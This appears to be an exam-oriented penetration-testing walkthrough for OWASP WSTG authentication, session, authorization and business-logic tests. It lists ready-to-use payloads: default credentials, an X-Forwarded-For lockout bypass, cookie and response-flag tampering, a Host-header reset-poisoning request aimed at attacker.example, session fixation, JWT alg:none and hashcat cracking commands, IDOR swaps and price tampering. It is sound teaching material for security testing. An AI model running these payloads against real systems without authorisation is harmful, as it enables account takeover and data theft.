# Phase 5 – WSTG Common Attacks: Walkthrough + Guide

**Tags:** `ASYNC` start at once, keep working while it runs · `MANUAL` Burp Repeater/curl, no automation replaces it · `EXTRA` only when a question or a blocker points to it. Every block keeps its WSTG ID.

**Colour code (on every step heading):** <span style="background:#b7e4c7;color:#000">&nbsp;🟩 Green = mandatory&nbsp;</span> run it on every account/session/authz surface recon found, or as soon as the fact that triggers it appears (a branch, queued without waiting). <span style="background:#fff9b0;color:#000">&nbsp;🟨 Light yellow = optional&nbsp;</span> run it only when a question points to it, as a fallback, or if time allows. The emoji squares keep the code visible in viewers that ignore background colours.

**How to use it:** *Study* by reading the context lines and **Watch** notes. *Execute* by jumping to the payload and reading only the **Read** line. Blocks A–M follow the order you work in. Inside each block, core payloads come first and the ones with a *When* line are triggered extras. Every block ends with a **Next** column. It is a pointer, not a gate: the stages in the *Summary* set the sequence, and a branch (CSRF, JWT, IDOR) is queued when its trigger shows, without waiting for it. **If it fails** points to a section of [📜 cheatsheet.md](<./📜 cheatsheet.md>). The question lookup, the discovery map and troubleshooting are at the end.

***

## Summary

**Goal.** Turn every account, authentication, session and authorization surface Phase 1 recon found — registration, login, password reset, MFA, session cookies, role-gated endpoints, object IDs in URLs, state-changing forms, multi-step workflows — into a confirmed logic flaw, then answer the *exact* data point a question asks for: another user's data, an elevated role, a forged token, a bypassed step. This phase attacks entry points Phase 1 already mapped; it does not go looking for new ones.

**Ground rules (they apply to every stage).**
- **The question is a scenario, not an invitation to attack every control.** "Can user A see user B's invoice" needs one IDOR swap, not a full account-takeover chain. Read what is actually being asked before testing.
- **This phase is the widest WSTG scope of any folder** — `WSTG-IDNT-01` through `05`, `WSTG-ATHN-01` through `11`, `WSTG-ATHZ-02` through `05`, `WSTG-SESS-01` through `10`, `WSTG-CONF-07`, and `WSTG-BUSL-01` through `07` plus `10`. Do not assume one confirmed flaw rules out the others — expect several to be independently testable on the same target.
- **Two accounts beat one, every time.** Self-register a second user (or ask for one) the moment registration is open; almost every block here (IDOR, privilege escalation, session puzzling, CSRF) needs a second identity to compare against.
- **Logic flaws, not injection.** Nothing in this phase relies on breaking SQL/XML/shell syntax — the bug is the application trusting a client-controlled value (a role field, an object ID, a session attribute, a `mfa_required` flag) that it should re-check server-side. Confirm by comparing two authenticated sessions, not by forcing an error.
- **Brute force is throttled and bounded.** Burp Community's Intruder is rate-limited; never hammer a lockout/MFA/reset-token test past what the question needs. A handful of requests confirms weak lockout or token entropy — a multi-thousand-request brute force is not the exam's intent and risks locking the only account you have.
- **Time-box every candidate.** Confirm the surface exists (does registration work, is the ID visible, does the cookie change at all) in a handful of requests before building the full flaw. A control that resists the basic probe in blocks B–L is not the one the question is about.
- **A Kali reset wipes everything.** Copy confirmed requests, tokens, decoded JWTs and PoC files to the host PC as you go, same as every other phase.

**Three ideas hold the process together.**
- **Compare, don't guess.** Every flaw in this phase is proven by comparing two states — two accounts, two requests, before/after a step, with/without a token — never by a single payload firing an error. Build the baseline first.
- **The client is not the source of truth.** A role in a hidden field, an `mfa_required` flag in a JSON response, a `jwt` claim, a session attribute from a different flow — the application that trusts any of these without a server-side re-check is the actual bug, and tampering with that exact value is the actual test.
- **Horizontal first, vertical second.** Confirm you can reach another same-privilege user's data (horizontal IDOR) before trying to reach an admin-only function (vertical privilege escalation) — the first is usually faster to prove and often reuses the same swapped ID.

**Restart rule.** Every new surface this phase itself turns up — a role name revealed by an error, an object ID pattern found while testing IDOR, a session attribute set by one workflow and read by another — re-enters the process at the matching block (usually K for IDs, I for session attributes).

**Root checks.** What every candidate surface gets, in this order: identify the control (account, credential, session, authorization, business rule) → build the two-state baseline (two accounts, before/after, with/without) → swap the client-controlled value → confirm the server honoured the tampered value → escalate only as far as the question needs (blocks B–L). Skipping the baseline is the single biggest cause of a false "it's vulnerable" call — a response that merely *looks* different is not proof without a clean baseline to diff against.

**The process in eight stages.** Each one says why it exists, what it hands to the next, and which block holds its payloads.

**Stage 0 · Prepare (block A).** Pull every account/session surface from Phase 1: registration, login, password reset, MFA, logout, and any endpoint carrying an object ID or a role name. Register a second account now, before any block below needs it.

**Stage 1 · Accounts and identity (block B; `WSTG-IDNT-01`–`05` start here).** Registration, provisioning and username policy are tested once per target, early, because a weak policy or an enumerable username list feeds directly into block C's credential attacks.

**Stage 2 · Credentials and lockout (block C; `WSTG-ATHN-01`,`02`,`03`,`07`).** Confirm the channel is encrypted, try default creds, probe lockout, and check the password policy — cheap, high-value tests that often answer a question outright.

**Stage 3 · Authentication logic flaws (block D; `WSTG-ATHN-04`).** Tamper a client-controlled auth decision (a flag, a response field, a direct URL) instead of guessing a password — this is where most non-credential authentication bypasses live.

**Stage 4 · Reset, remember-me, alternative channels (block E; `WSTG-ATHN-05`,`06`,`08`,`09`,`10`).** Password reset token quality is the highest-value sub-block here — a predictable or Host-header-poisoned reset link is a full account takeover.

**Stage 5 · MFA (block F; `WSTG-ATHN-11`).** Test whether the second factor is actually enforced server-side, not just presented client-side.

**Stage 6 · Session management (blocks G, H, I, J; `WSTG-SESS-01`–`10`, `WSTG-CONF-07`).** Cookie attributes, fixation, timeout, logout, CSRF, hijacking/puzzling and JWT each get their own block, because each has a distinct confirmation payload and a distinct fix.

**Stage 7 · Authorization and business logic (blocks K, L; `WSTG-ATHZ-02`–`05`, `WSTG-BUSL-01`–`07`,`10`).** IDOR and privilege escalation reuse the two-account baseline from Stage 0; business logic flaws (price/quantity tampering, workflow skipping, race conditions) are tested last because they need the authenticated session every earlier stage already built.

**Where things run (this phase needs fewer automated tools than Phases 3–4).**
- **Burp Repeater, the main channel:** every comparison test — two accounts, two tabs, side by side. Rename tabs `<SURFACE>-<ACCOUNT>`.
- **Two browser profiles (or one incognito + one normal), same proxy:** the fastest way to hold two authenticated sessions open at once for IDOR/CSRF/session comparisons.
- **A terminal:** `jwt_tool`/`hashcat` for JWT work (block J), `curl` for header/cookie/HSTS checks, Burp's Repeater/Intruder (throttled) for bounded lockout and reset-token checks.

**Three questions to ask after every result.** (1) *Which value did I tamper, and did the server honour it* — a role, an ID, a flag, a token claim? (2) *Is this horizontal (same privilege, different owner) or vertical (different privilege)* — it decides which account pair proves it? (3) *Do I already have the value the question asked for*, or does one more confirmed step (CSRF PoC, forged JWT, replayed reset token) get it?

**What this phase is not.** It is not recon — Phase 1 already found the login/registration/session endpoints; a surface this phase never probes is a surface never tested, so go back to Phase 1 if the inventory looks thin. It is not SQLi, file/command injection or XXE, even when the same login field is also vulnerable to one of those — note the lead and keep this phase to its own WSTG IDs. Directory traversal (`WSTG-ATHZ-01`) belongs to Phase 4, not here, despite sharing the `ATHZ` prefix.

**Four foundational ideas.** Every block below is one of them.

| Idea | What it is | Blocks |
|---|---|---|
| Baseline comparison | Two accounts, or one account before/after, diffed to prove a flaw instead of guessing | B, C, D, G, I, K, L |
| Client-controlled trust | A role, flag, ID or token the server should re-check but does not | D, F, K, J |
| Token/credential quality | Entropy, predictability, reuse and expiry of a secret value | C, E, G, J |
| Workflow/state integrity | Steps, session attributes or totals that should not survive reordering or tampering | D, I, L |

**What depends on what.** This is why the stage order above is fixed, not arbitrary.

| Step | Needs | Produces |
|---|---|---|
| Second account | Open registration (or a provided second credential) | A baseline identity for every comparison test below |
| Username/policy probe | The Phase 1 login/registration inventory | A confirmed enumeration oracle or weak policy, feeding block C |
| Credential/lockout probe | The username oracle (if any) | Default-cred hits, lockout behaviour, password-policy limits |
| Auth logic probe | A login flow with a client-visible decision point | A bypassed auth check, or a ruled-out candidate |
| Reset/MFA probe | A password-reset or MFA-enabled account | A token-quality verdict, or a bypassed second factor |
| Session probe | An authenticated session | Cookie-attribute, fixation, timeout and CSRF findings |
| JWT decode | A captured token | Algorithm, claims, and a forgeable/weak-secret verdict |
| IDOR/privesc probe | Two accounts, or one low-privilege account | A confirmed cross-account or cross-role access |
| Business logic probe | An authenticated session in a multi-step flow | A confirmed tampered total, skipped step, or race condition |

***

## Conventions

| Placeholder | Meaning |
|---|---|
| `<URL>` | The page or endpoint under test |
| `<USER_A>` / `<USER_B>` | Two distinct accounts, ideally same privilege level |
| `<ADMIN>` | A higher-privilege role name or account, when one exists |
| `<SESSIONID>` / `<COOKIE>` | The session cookie's name and value |
| `<JWT>` | A captured JSON Web Token |
| `<ID>` / `<OBJID>` | A numeric, GUID or encoded object reference in a request |
| `<PARAM>` | The field, header or cookie being tested |
| `<TOKEN>` | A CSRF token, reset token, or MFA code |
| `<REQ_FILE>` | A saved raw HTTP request, `recon/req-<name>.txt` |
| `<SCHEME>` / `<VHOST>` / `<PORT>` | Same meaning as Phase 1 |
| `<PROXY>` | `127.0.0.1:8080`, same as Phase 1 |

**The baseline every block reuses:** log in as `<USER_A>`, capture the authenticated request to the target feature in Repeater, then repeat the same login as `<USER_B>`. Keep both tabs open side by side — almost every payload below is "take `<USER_A>`'s request, substitute one value, send it while authenticated as `<USER_B>` (or vice versa)".

## A. Prepare

Run in Kali:

```bash
mkdir -p recon
grep -rohE 'name="[^"]*(user|pass|token|csrf|role|id)[^"]*"' recon/ 2>/dev/null | sort -u
grep -rohE 'https?://[^"'"'"' ]+/(login|register|signup|forgot|reset|logout|account|profile|admin)[^"'"'"' ]*' recon/ 2>/dev/null | sort -u
```

Pull from Phase 1's inventory: login, registration, password-reset, MFA, logout and account/profile pages; any URL or form field carrying a numeric/GUID ID; role names seen in errors, JS files or hidden fields; the session cookie's name. Register `<USER_B>` now if self-registration is open — most blocks below need it. In Burp, save a clean authenticated request for `<USER_A>` and for `<USER_B>` to `recon/req-a.txt` / `recon/req-b.txt`.

## B. 🟩 Accounts, registration and enumeration (`WSTG-IDNT-01`–`05`)

**Account enumeration — compare login/register/reset responses for a known-valid vs. known-invalid username:**

```text
POST /login   user=<KNOWN_VALID>&pass=wrongpass123
POST /login   user=definitely-not-a-user&pass=wrongpass123
```

| Response | Meaning |
|---|---|
| Different error text ("wrong password" vs. "user not found") | Enumeration confirmed (`WSTG-IDNT-04`) |
| Different status code or timing (valid user takes longer — password hash is computed) | Enumeration confirmed via timing |
| Identical response, identical timing | Not enumerable here; try register/forgot-password forms too — each is a separate oracle |

**Registration process (`WSTG-IDNT-02`):** does it confirm the email before granting access? Can a role/privilege field be tampered during signup?

```text
POST /register
username=test1&password=Test123!&role=admin
```

A created account with elevated privilege (block K confirms by logging in as it) is a direct finding. Also check whether the same email/username can register twice, and whether a CAPTCHA or email-confirmation step is actually enforced server-side or only client-side.

**Account provisioning (`WSTG-IDNT-03`):** if an admin provisions accounts, is the temporary password predictable (username-based, sequential, same for every new account)? Is it sent over a channel you can intercept (email link in plaintext, SMS)?

**Username policy (`WSTG-IDNT-05`):** does the app expose a canonical username format (`firstname.lastname`, sequential IDs) that makes every other account's username guessable? Note it as a lead feeding block C/K, not a standalone finding.

**Role definitions (`WSTG-IDNT-01`):** read any available documentation, error message, or JS file (`roles.js`, API schema) naming roles — feeds the client-controlled role test above and block K's privilege escalation.

**Next:** enumerable usernames feed block C's credential attacks directly; a tamperable role field feeds block K.

## C. 🟩 Credentials, lockout and policy (`WSTG-ATHN-01`,`02`,`03`,`07`)

**Transport (`WSTG-ATHN-01`):** confirm the login form posts over HTTPS, not HTTP, and that no fallback plaintext endpoint exists.

```bash
curl -sk -I "http://<VHOST>/login"
```

A `30x` redirect to HTTPS is correct; a `200` serving the form over plain HTTP is the finding.

**Default credentials (`WSTG-ATHN-02`):** try the shipped defaults for any fingerprinted CMS/admin panel (Phase 1/7's fingerprint) plus the generic set below.

```text
admin:admin        admin:password        admin:<empty>
root:root          administrator:admin   test:test
```

**Weak lockout (`WSTG-ATHN-03`):** send a bounded number of wrong attempts (5–10, not hundreds) and observe whether the account locks, and whether the lockout can be reset by changing a client-controlled value.

```text
X-Forwarded-For: 10.10.10.<N>     (increment per attempt)
```

| Response | Meaning |
|---|---|
| Lockout triggers after N attempts, consistent across headers | Lockout present — note the threshold |
| Lockout never triggers | Weak/no lockout — enables unlimited guessing (note, do not actually brute-force past what the question needs) |
| Lockout resets when `X-Forwarded-For`/`User-Agent` changes | Lockout keyed on a spoofable value — bypassable |

**Weak password policy (`WSTG-ATHN-07`):** on registration or password-change, try a single-character, all-numeric, or common password (`123456`, `password`, the username itself).

```text
POST /register   username=test2&password=1
POST /change-password   new_password=<same_as_old>
```

Accepted with no complexity/length/reuse check is the finding.

**Next:** a confirmed valid username (block B) narrows credential attacks to that account; weak lockout feeds Intruder-based testing in block E's reset-token work with the same throttling discipline.

## D. 🟩 Authentication bypass logic (`WSTG-ATHN-04`)

Non-SQLi logic flaws that skip or falsify the authentication decision itself. Test in this order — cheapest first:

**Forced browsing:** request a page that should require login directly, without ever authenticating.

```text
GET /dashboard
GET /admin/panel
```

**Response/flag tampering:** intercept the login response and flip a client-trusted success flag before the app acts on it.

```json
{"success":false,"role":"user"}  →  {"success":true,"role":"admin"}
```

**Cookie/parameter tampering:** a boolean or role value set client-side and trusted without a server-side session check.

```text
Cookie: authenticated=false   →   Cookie: authenticated=true
Cookie: role=user             →   Cookie: role=admin
```

**Multi-step login flaw:** in a two-step (username, then password/MFA) flow, request step 2's endpoint directly without completing step 1, or replay step 1's success response against a different username.

**HTTP verb tampering:** if an auth check is enforced on `POST` only, try the same request as `GET`, `HEAD`, or with a method override header.

```text
X-HTTP-Method-Override: GET
```

| Response | Meaning | Next |
|---|---|---|
| The protected page renders with no credential sent | Forced-browsing bypass confirmed | Document the missing check; test every other protected page the same way |
| Flipping the flag/cookie grants access | Client-trust bypass confirmed | Note which value was trusted; check if it also grants elevated role (block K) |
| Verb change bypasses the check | Inconsistent enforcement across methods | Confirm the action actually executes, not just a `200` |
| Nothing changes | Not this flaw here | Move to block E/F or the next surface |

## E. 🟨 Password reset, remember-me, alt channels (`WSTG-ATHN-05`,`06`,`08`,`09`,`10`)

**Password reset token quality — the highest-value test in this block.** Request a reset for `<USER_A>`, capture the token/link, and check:

```text
Is it short, sequential, timestamp-derived, or the same length/charset every time?
Does it still work after being used once?
Does it still work after a new reset is requested (old token not invalidated)?
Does it expire, and is the expiry actually enforced server-side?
```

**Host header poisoning (classic reset-link takeover):** if the reset email builds its link from the request's `Host` header, point it at a domain you control.

```text
POST /forgot-password HTTP/1.1
Host: attacker.example
Content-Type: application/x-www-form-urlencoded

email=<USER_A_EMAIL>
```

If the emailed link uses `attacker.example` instead of the real host, the token leaks to any server logging that domain's requests — a full account-takeover primitive.

**Security questions (`WSTG-ATHN-08`):** low-entropy questions (mother's maiden name, favourite colour) are guessable or OSINT-able; note as a finding without needing a real OSINT pass during the exam.

**Password change/reset functionality (`WSTG-ATHN-09`):** does changing the password require the *current* password? Does it invalidate other active sessions?

**Remember-me (`WSTG-ATHN-05`):** decode the persistent cookie; a weakly encoded value (`base64(username:timestamp)`, a predictable token) lets you forge another user's remember-me cookie.

```bash
echo "<COOKIE_VALUE>" | base64 -d
```

**Browser cache (`WSTG-ATHN-06`):** after logging out, use the browser's back button on a previously authenticated page, and check response headers.

```bash
curl -sk -I "<SCHEME>://<VHOST>/account" -b "<COOKIE>"
```

Missing `Cache-Control: no-store` / `Pragma: no-cache` on a sensitive page is the finding — content may be served from local cache after logout on a shared machine.

**Alternative channel (`WSTG-ATHN-10`):** if a mobile API, legacy endpoint, or Basic-Auth path exists alongside the main web login, test whether it enforces the same lockout/MFA/complexity rules — it frequently does not.

## F. 🟨 Multi-factor authentication (`WSTG-ATHN-11`)

**Confirm enforcement is server-side, not a client-side gate**, in this order:

```text
1. Complete step 1 (password), then request the post-MFA landing page directly — does it load without the code?
2. Intercept the step-1 response and flip "mfa_required":true to false before the client acts on it.
3. Submit any 6-digit code (or a known-bad one) and see whether the server actually validates it.
4. If a "trust this device" cookie exists, copy it to a different session/browser and see if MFA is skipped there too.
```

**OTP brute force — bounded, not exhaustive:** if lockout (block C) is weak and the code space is small (4–6 digits, no rate limit), a short, throttled Intruder run against the OTP field confirms it; stop once the point is proven, do not exhaust the keyspace on a shared exam target.

| Response | Meaning |
|---|---|
| Post-MFA page loads without a code | MFA is a client-side gate only — bypass confirmed |
| Flipped flag grants access | Server trusts a client-supplied MFA-passed flag — bypass confirmed |
| Code accepted without real validation, or never expires/invalidates | Weak MFA implementation |
| None of the above | MFA enforced correctly here; move on |

## G. 🟩 Session cookie attributes and HSTS (`WSTG-SESS-01`,`02`; `WSTG-CONF-07`)

```bash
curl -sk -I "<SCHEME>://<VHOST>/login" -c - | grep -i "set-cookie\|strict-transport"
```

| Attribute/header | Missing means |
|---|---|
| `Secure` | Cookie sent over plain HTTP too — interceptable on shared networks |
| `HttpOnly` | Cookie readable by JS — a found XSS (Phase 2) becomes session theft |
| `SameSite=Strict/Lax` | Cookie sent on cross-site requests — feeds CSRF (block H) |
| `Strict-Transport-Security` (`WSTG-CONF-07`) | No forced HTTPS upgrade — a MITM can downgrade to HTTP and intercept the session |

**Session management schema (`WSTG-SESS-01`):** confirm the session identifier is high-entropy (long, random) by capturing several and comparing — a short or incrementing ID is predictable/brute-forceable.

## H. 🟩 Session fixation, timeout and logout (`WSTG-SESS-03`,`06`,`07`)

**Fixation (`WSTG-SESS-03`):** capture the session ID *before* login, force it on the victim (a URL parameter or a pre-set cookie if the app accepts one), then log in — check whether the ID stays the same after authentication.

```text
GET /login;jsessionid=<ATTACKER_CHOSEN_ID>
```

Same ID pre- and post-login means the app never rotates it — the attacker's pre-known ID becomes valid the moment the victim logs in.

**Timeout (`WSTG-SESS-07`):** leave a session idle past any stated timeout window, then replay a captured request — still accepted means no server-side idle enforcement.

**Logout (`WSTG-SESS-06`):** log out, then replay the pre-logout session cookie against a protected endpoint.

```bash
curl -sk "<SCHEME>://<VHOST>/account" -b "<SESSIONID>=<CAPTURED_VALUE>"
```

Still `200` with real content after logout means the server never invalidated the session — the cookie remains a live credential.

## I. 🟨 Session hijacking, puzzling and exposed variables (`WSTG-SESS-04`,`08`,`09`)

**Exposed session variables (`WSTG-SESS-04`):** check whether the session ID or sensitive data leaks into the URL, the `Referer` header on an outbound link, or a hidden form field.

```text
GET /page?jsessionid=<VALUE>
```

A session ID in the URL leaks via browser history, proxy logs, and the `Referer` header of any link clicked from that page.

**Session puzzling (`WSTG-SESS-08`):** a session attribute set by one workflow (e.g., a password-reset flow setting `session.user = target`) read by an unrelated one (e.g., the main login flow trusting `session.user` without re-checking the password) — confirm by starting flow A partway, then jumping to flow B and checking whether A's partial state is honoured.

**Session hijacking (`WSTG-SESS-09`):** confirm the session ID's entropy/predictability (reuse block G's capture) and whether multiple concurrent sessions from different source IPs are allowed without any binding/re-auth challenge.

## J. 🟨 JSON Web Tokens (`WSTG-SESS-10`)

```bash
echo "<JWT_HEADER>" | base64 -d; echo "<JWT_PAYLOAD>" | base64 -d
```

Decode header and payload (no secret needed — JWTs are signed, not encrypted). Check, in order:

```text
1. "alg":"none" accepted?        → strip the signature, set alg to none, re-send
2. Weak HMAC secret (HS256)?     → hashcat/jwt_tool against a wordlist
3. RS256→HS256 confusion?        → re-sign with the server's own public key as the HMAC secret
4. "kid" header path traversal?  → point kid at a predictable local file used as the key
5. Expired/replayed token still accepted? → replay after "exp" has passed
6. Claim tampering (role/sub) with a known/cracked secret → re-sign and replay
```

```bash
jwt_tool <JWT> -X a                      # alg:none attack
hashcat -a 0 -m 16500 <JWT_FILE> <WORDLIST>   # HS256 secret cracking
```

A successfully forged token that the server accepts (confirmed by requesting a protected endpoint with it) is the finding — note which attack worked and which claim you controlled.

## K. 🟩 Authorization: IDOR and privilege escalation (`WSTG-ATHZ-02`–`05`)

**IDOR — horizontal, the fastest confirmation:** take `<USER_A>`'s authenticated request to their own object, swap the ID for one belonging to `<USER_B>`, and send it while still authenticated as `<USER_A>`.

```text
GET /api/orders/1042        (USER_A's own order)
GET /api/orders/1043        (same request, USER_B's order ID, sent as USER_A)
```

| Response | Meaning |
|---|---|
| `<USER_B>`'s data renders | IDOR confirmed (`WSTG-ATHZ-04`) |
| `403`/`404`/redirect | Authorization check present for this ID |
| Error naming the object but no data | Inconclusive — try a GUID/encoded ID format too, IDs are not always sequential integers |

**Privilege escalation — vertical (`WSTG-ATHZ-03`):** as a low-privilege user, request an admin-only endpoint directly, or replay an admin action with your own low-privilege session.

```text
GET /admin/users
POST /api/users/<OBJID>/role   {"role":"admin"}
```

**Bypassing authorization schema (`WSTG-ATHZ-02`):** test whether access control is enforced consistently across methods, content types and API versions — a REST endpoint and its legacy/`v1` equivalent sometimes diverge.

```text
GET  /api/v2/admin/report   → 403
GET  /api/v1/admin/report   → 200  (older version never got the same check)
```

**Parameter pollution as an authz bypass:** some frameworks resolve duplicate parameters inconsistently between the access-control layer and the business logic layer.

```text
GET /account?user_id=<USER_A_ID>&user_id=<USER_B_ID>
```

**Next:** a confirmed vertical escalation (an admin role reachable from a user account) often directly answers the exact question asked; a confirmed horizontal IDOR feeds block L if the object is part of a larger workflow (an order, a cart).

## L. 🟨 Business logic flaws (`WSTG-BUSL-01`–`07`,`10`)

Test only the workflow(s) the scenario names — this block is the broadest and least automatable, so let the question pick the entry.

| Flaw | Test | WSTG |
|---|---|---|
| Client-side price/total trust | Intercept and change a price/discount/total field the server should recompute | `BUSL-01` (data validation) |
| Negative or oversized quantity | `quantity=-5` or `quantity=99999999` in a cart/order request | `BUSL-01` |
| Step skipping | Request a later workflow step's endpoint directly, skipping an earlier validation/payment step | `BUSL-06` (workflow circumvention) |
| Forged/replayed request | Resubmit a captured request (e.g., "apply coupon") outside its intended single-use context | `BUSL-02` (forging requests) |
| Integrity check bypass | Tamper a value protected only by a client-side hash/signature the server re-trusts verbatim | `BUSL-03` |
| Race condition | Fire the same request (redeem coupon, withdraw funds) concurrently with Burp's "Send group in parallel" | `BUSL-04` (process timing) |
| Function/rate limits | Exceed a stated limit (API calls/minute, items per order) and see if it is enforced | `BUSL-05` |
| Abuse defenses | Confirm any anti-automation control (CAPTCHA, rate limit) is actually server-enforced, not cosmetic | `BUSL-07` |
| Payment functionality | Currency/amount manipulation, negative payment amount, discount/coupon reuse | `BUSL-10` |

```text
{"item":"sku123","quantity":1,"price":99.99}   →   {"item":"sku123","quantity":1,"price":0.01}
```

A server that recomputes price/total server-side and ignores the client's value is not vulnerable here — confirm the *response total* actually used the tampered value, not just that the request was accepted.

## M. Conditional checks and close

- **CSRF, if not yet tested:** any state-changing request sent without a per-session, unpredictable, validated token is a candidate — build an auto-submitting HTML PoC and confirm it executes the action while the victim's session cookie is attached. See the [cheatsheet](<./📜 cheatsheet.md>) for the PoC template.
- **Clickjacking:** a missing `X-Frame-Options`/`frame-ancestors` on a sensitive page is tested in Phase 2 (client-side); note it here only if it directly enables one of this phase's CSRF-style findings.
- **Finish:** record the surface, the tampered value, the two-account comparison, the WSTG ID and the exact answer. Copy decoded JWTs, saved requests and PoC files to persistent host storage. Recheck every in-scope surface if asked to count findings.

## Troubleshooting

| What happens | What to do |
|---|---|
| Enumeration responses look identical | Try register and forgot-password forms too, each is a separate oracle; compare timing, not just text |
| Lockout/MFA test produces no signal | Confirm the threshold with a few more bounded attempts; check if it resets on a spoofable header |
| Reset token looks random | Request several in a row and diff them for a pattern before concluding it is unpredictable |
| Flag/cookie tampering changes nothing | Confirm you are editing the value the server actually reads (check both cookie and body); try the response-tampering variant instead of the request |
| IDOR swap returns `403`/`404` | Try a different ID format (GUID vs. integer), a different HTTP method, and a different endpoint version |
| Privilege escalation request is rejected | Confirm the session is genuinely authenticated as the low-privilege account first; try the API-version/verb-tampering variants |
| JWT forgery fails | Re-check you based the new token on the real header/payload structure; confirm the algorithm swap actually matches what the server accepts |
| Business logic tamper is accepted but total doesn't change | Server recomputed server-side — not a finding; look for a different field the server trusts verbatim |
| `403`, generic error, identical response everywhere | Possible filter or consistent enforcement; note the control as working and move to the next surface |
| Kali resets | Restore saved requests, decoded tokens and PoC files from host storage; re-register test accounts if needed |

For extended variants and worked examples, see the [cheatsheet](<./📜 cheatsheet.md>).
